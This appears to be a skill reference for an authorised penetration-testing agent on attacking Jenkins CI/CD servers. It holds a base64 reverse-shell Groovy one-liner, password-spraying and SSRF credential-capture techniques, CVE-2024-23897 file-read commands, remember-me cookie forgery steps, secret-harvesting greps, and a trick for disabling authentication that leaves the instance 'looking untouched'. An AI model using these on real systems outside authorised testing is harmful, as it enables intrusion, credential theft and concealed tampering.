
# CICD Pipeline Abuse — Jenkins

Operator-provisioned tools used here: check `command -v nord-stream`.
If a required tool is missing, hand back its exact prerequisite; workers do not install it
(`rules/core.md` §5). Other available branches may continue without claiming the missing coverage.

Scope/ROE and severity caveats, and the two-moves / runner-risk framing: see `cicd-methodology`.

## Jenkins

**Unauthenticated recon.** What it lists with no login: `references/read-only-listing.md`. The `/oops`/`/error` page footer discloses the Jenkins version; Metasploit's `auxiliary/scanner/http/jenkins_enum` and `jenkins_command` automate discovery and an unauthenticated-command-execution check. [gquere/pwn_jenkins](https://github.com/gquere/pwn_jenkins) is the toolkit referenced throughout — password spraying, build-log secret dumping, and offline credential decryption scripts.

**Login and access.** If SSO is configured, test with an authorized test account first for account-mapping misconfigurations before assuming SSO is a hard boundary. Don't assume a lockout policy exists — password spraying and reversed-username-as-password patterns are worth trying. **SCM-to-internal-CI pivot**: orgs commonly whitelist their SaaS SCM provider's IP ranges for webhook delivery to an otherwise network-restricted internal Jenkins — an attacker who can create a repo and webhook on that SaaS platform can originate a request from within the allowlisted range, reaching internal Jenkins directly regardless of the IP restriction.

**Authenticated abuse.** The `testConnection`/FormValidation endpoints many plugins expose (`/descriptorByName/<Class>/testConnection`) frequently skip both the POST-method requirement and any permission check — switching to GET and dropping the CSRF crumb often works unauthenticated, and if the plugin reuses a stored credential to attempt the test connection, pointing the target host/URL parameter at an attacker-controlled listener turns this into an SSRF oracle and, depending on the plugin, direct credential theft. Separately, if the current user can create or modify a Jenkins **node** and SSH credentials are already stored for reaching other nodes, registering a new node pointing at an attacker-controlled host with a non-verifying host-key policy captures those credentials the moment Jenkins connects.

**Pipeline exploitation.** A pipeline's definition (`Jenkinsfile`) may live in the same repo it builds, or in a separate repo to decouple pipeline-definition access from source-repo access — check which: write access to a Jenkinsfile is a direct RCE path regardless of Jenkins-level permissions. Credentials loaded via `withCredentials` must match the exact binding type the credential was stored as (a type mismatch throws a descriptive error — a useful enumeration signal):
```groovy
withCredentials([usernamePassword(credentialsId: 'flag2', usernameVariable: 'U', passwordVariable: 'P')]) { sh 'env' }
withCredentials([string(credentialsId: 'flag1', variable: 'SECRET')]) { sh 'env' }
```
Different **nodes/agents** frequently carry different cloud credentials and different network reachability; the **Built-in Node** (the controller's own node) is an especially valuable target, reachable directly via `agent {label 'built-in'}` in a pipeline.

**Three RCE paths, roughly in increasing order of stealth.**
**Creating or modifying a Freestyle project** is the noisiest (needs
project-creation or per-project configure/build rights) but has a
useful remote-trigger variant once "Trigger builds remotely" is
enabled: `curl <user>:<api_token>@<jenkins>/job/<name>/build?token=<token_name>`.
**Creating or modifying a Pipeline** is functionally identical but via
Pipeline syntax instead of a Freestyle build step. **The Groovy Script
Console** (`/script`, gated by the `Administer` permission) avoids
creating any new job at all:
```groovy
def proc = 'bash -c {echo,<base64-of-reverse-shell>}|{base64,-d}|{bash,-i}'.execute()
```

**Arbitrary file read → forged admin session — two different advisories, do not conflate them.**

- **CVE-2024-23897** (SECURITY-3314): the built-in CLI's args4j parser expands an `@` followed by a file path in an argument into that file's contents. Affected: Jenkins ≤ 2.441 and LTS ≤ 2.426.2; fixed in 2.442, LTS 2.426.3 and 2.440.1.
  Attackers with **Overall/Read** read whole files; without Overall/Read only the first few lines (three seen), unless the anonymous user holds permissions. Binary files (secret keys) are readable with limits that depend on the controller's default character encoding.
  Version tell: the `X-Jenkins` response header (`curl -sI https://<jenkins>/login`). Proof of the primitive is a one-line read of a non-sensitive file with the
  CLI jar, served by the controller at `<url>/jnlpJars/jenkins-cli.jar` (`java -jar jenkins-cli.jar -s <url> help @/etc/hostname` reflects file content in the error output; the exact output depends on the command used) — on an engagement host that is an exploit-class request: run it only under the engagement's gate for the target.
  Reading `secrets/*`, `users/*.xml` or `credentials.xml` is credential collection: evidence files, `record_cred`, and only where the authorisation covers it.
- **CVE-2024-43044** (SECURITY-3430): `ClassLoaderProxy#fetchJar` in the Remoting library lets **agent processes, code running on an agent, and attackers with Agent/Connect permission** read arbitrary controller files. Affected: Jenkins ≤ 2.470 and LTS ≤ 2.452.3;
  fixed in 2.471, LTS 2.452.4 and 2.462.1 (the controller needs the fix; older agents remain safe to use). The binary-file limitation of 3314 does not apply here. The precondition is agent-side code execution or an agent secret, **not** Overall/Read.

The follow-on shared by both: once binary secrets can be read, forge a **"Remember me" cookie** for an administrator, or reach the other chains (Resource Root URL RCE variants, stored XSS through build logs, CSRF crumb forgery,
decrypting stored secrets). The offline remember-me forgery: read `$JENKINS_HOME/users/*.xml` (username, user seed), `secret.key`, `secrets/master.key` and the remember-me MAC key file; derive an AES-128 key from `master.key` to decrypt the MAC key file itself (validating its
`::::MAGIC::::` suffix); construct the token as `username:expiryTime:userSeed:secretKey` and sign it with HMAC-SHA256 using the decrypted MAC key; base64-encode `username:expiryTime:signature` as the forged `remember-me` cookie. Paired with a fetched CSRF crumb, that cookie
authenticates to `/scriptText` for Groovy execution. Requires the "Remember me" feature on (the default) and a known administrator username.

**Advisory/version coverage for any Jenkins (do this before spending time on a technique).** Core version from the `X-Jenkins` header; plugin versions from an authenticated `/pluginManager/api/json?depth=1&tree=plugins[shortName,version]` (or the UI's installed-plugins page).
Core advisories are dated pages under `https://www.jenkins.io/security/advisories/` and plugin advisories list the affected plugin and versions; compare weekly versus LTS line numbers carefully (a fix lands in a weekly and in the LTS lines separately). Old instances may answer to CVE-2018-1000861 (Stapler) and CVE-2017-1000353
(remoting/serialization). Hand the exact core and plugin versions to the `cve` helper (a handler gives it the product, exact version and where it was read); an advisory that matches the version is a lead until its precondition is checked (permissions, enabled features).

**Low permissions are not harmless: saved configuration and submitted forms are deserialized.**
**Assumption:** code execution needs Administer or a build step. The core advisories of 2026-09-02 and 2026-10-28 let **Overall/Read**, **Item/Configure** or **Agent/Configure** reach code execution, controller file reads or an approval bypass through `config.xml` posts, form binding and agent names, and an unauthenticated visitor could win a race for the admin account while the setup wizard replaced its initial one.
**Signal:** an old weekly or LTS line; anonymous read or open self-registration; an "Unlock Jenkins" or setup page.
**Test:** read the version, what your account holds (`references/read-only-listing.md` § What an account may list) and which of the pages above open, and give both to the CVE lookup.
**Proof:** belongs to a lab instance of the same version: the payloads write to the controller, and racing a setup wizard takes the instance over.
**Not it:** a patched line; a permission the matrix grants nobody you can become.
Also: revoking an API token may leave a remember-me session it created, so note that in cleanup advice.

**Shared Library poisoning.** Pipelines load libraries with `@Library('name@ref')` (Pipeline: Shared Groovy Libraries plugin). **Global** libraries (Manage Jenkins → System → Global Pipeline Libraries, persisted in `org.jenkinsci.plugins.workflow.libs.GlobalLibraries.xml` under `JENKINS_HOME`) are *trusted*: their code runs outside the Groovy sandbox with access to Jenkins
internals, so write access to a global library's repository is controller-level code execution in every pipeline that loads it. Folder-level libraries run sandboxed. Review: which repository backs each library and who can push to it (branch protection, `references/scm-self-hosted-protection.md`);
**Load implicitly** (every pipeline loads it without asking); **Allow default version to be overridden** (a Jenkinsfile can pick `@Library('lib@attacker-branch')`, so anyone who controls a Jenkinsfile and a branch of the library repo chooses the code); the default version being a branch rather than a pinned tag/commit.
Test on a pod/lab Jenkins first; on a target, a library change is a `state-change` with a revert plan (`record_cleanup`).

**Inbound-agent TCP port and agent secrets.** *Manage Jenkins → Security → Agents → TCP port for inbound agents* is Disabled, Random or Fixed (50000 is the long-standing fixed default); agents connect over the Remoting protocol with a node name and a secret. Recon: `nmap -p 50000 <host>` and the `X-Jenkins-*` response headers on `/login` as returned.
The secret appears in `/computer/<node>/jenkins-agent.jnlp` and on the node page for users with Agent/Connect or Administer; a stolen secret lets an attacker's machine register as that agent and, on unfixed controllers, exercise CVE-2024-43044. Registering a rogue agent against an in-scope Jenkins is a `state-change` item.

**Post-exploitation.** The credential list an account sees only reflects `credentials.xml`
— **many plugins persist additional secrets in their own global or
per-job XML**, sometimes in plaintext despite UI masking:
```bash
grep -R "password\|token\|SecretKey\|credentialId" /var/lib/jenkins/*.xml
find /var/lib/jenkins/jobs -maxdepth 2 -name config.xml -exec grep -H "password\|token" {} \;
```
Encrypted secrets found this way (`<secret>{base64}</secret>` in `credentials.xml`/`build.xml`/`config.xml`) decrypt offline with `master.key` + `secrets/hudson.util.Secret` via `pwn_jenkins`' `jenkins_offline_decrypt.py` (operator-provisioned), or in-console via `println(hudson.util.Secret.decrypt("{...}"))`. With filesystem access to the Jenkins home directory, flipping `<useSecurity>true</useSecurity>` to `false` in `config.xml` and restarting disables authentication long enough to reset the admin password through the UI — then re-enable security and restart to leave the instance looking untouched.

Companion references (same topic, split for size): `skill_ref('cicd-methodology', 'gitlab-azdo')`.
